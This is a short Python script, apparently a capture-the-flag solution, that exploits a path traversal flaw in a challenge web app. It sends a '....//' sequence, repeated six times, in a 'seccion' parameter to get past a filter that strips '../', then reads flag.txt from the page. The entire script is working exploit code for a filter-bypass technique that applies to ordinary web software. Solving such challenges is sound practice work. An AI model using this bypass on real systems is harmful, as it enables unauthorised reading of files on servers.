#!/usr/bin/env python3
"""Uso: python3 solve.py http://direccion-del-reto"""
import re
import sys
import urllib.request

base = sys.argv[1].rstrip("/")
# Removing "../" from "....//" leaves "../".
page = urllib.request.urlopen(f"{base}/?seccion={'....//' * 6}flag.txt", timeout=15).read().decode()
print(re.search(r"<article>\s*(.+?)\s*</article>", page, re.S)[1])
